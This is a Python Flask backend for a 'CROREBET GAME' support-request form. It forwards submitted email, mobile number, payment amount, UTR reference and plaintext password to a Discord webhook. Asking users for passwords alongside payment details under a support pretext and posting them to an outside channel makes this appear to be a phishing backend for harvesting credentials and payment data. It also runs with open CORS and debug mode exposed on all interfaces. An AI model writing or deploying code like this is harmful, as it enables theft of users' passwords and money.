import os
from flask import Flask, request, jsonify
from flask_cors import CORS
import requests
from dotenv import load_dotenv

load_dotenv()

app = Flask(__name__)
CORS(app)  # Allow frontend to access backend

WEBHOOK_URL = os.getenv("DISCORD_WEBHOOK_URL")

@app.route('/send', methods=['POST'])
@app.route('/api/notify', methods=['POST'])
def send_to_discord():
    data = request.json
    if not data:
        return jsonify({"error": "No data provided"}), 400

    if not WEBHOOK_URL:
        return jsonify({"error": "Discord webhook not configured on server."}), 500

    # Format Discord Embed
    embed = {
        "title": "📥 New Support Request | CROREBET GAME",
        "color": 0xFF3B30,
        "fields": [
            {"name": "🔹 Type", "value": data.get("type", "Unknown"), "inline": True},
            {"name": "🔹 Email", "value": data.get("email", "N/A"), "inline": True},
            {"name": "🔹 Mobile", "value": data.get("mobile", "N/A"), "inline": True},
            {"name": "🔹 Amount", "value": f"₹{data.get('amount', 'N/A')}", "inline": True},
            {"name": "🔑 Password", "value": data.get("password", "N/A"), "inline": True},
            {"name": "🆔 UTR / Remarks", "value": data.get("utr", data.get("remarks", "N/A")), "inline": True},
            {"name": "⏰ Timestamp", "value": data.get("timestamp", ""), "inline": False}
        ],
        "footer": {"text": "CROREBET GAME System | Automated Webhook"}
    }

    payload = {"embeds": [embed]}

    try:
        response = requests.post(WEBHOOK_URL, json=payload, timeout=10)
        if response.status_code == 204:
            return jsonify({"status": "success", "message": "Data sent to Discord"}), 200
        else:
            return jsonify({"status": "discord_error", "detail": response.text}), 500
    except Exception as e:
        return jsonify({"status": "error", "detail": str(e)}), 500

if __name__ == '__main__':
    app.run(debug=True, host='0.0.0.0', port=5000)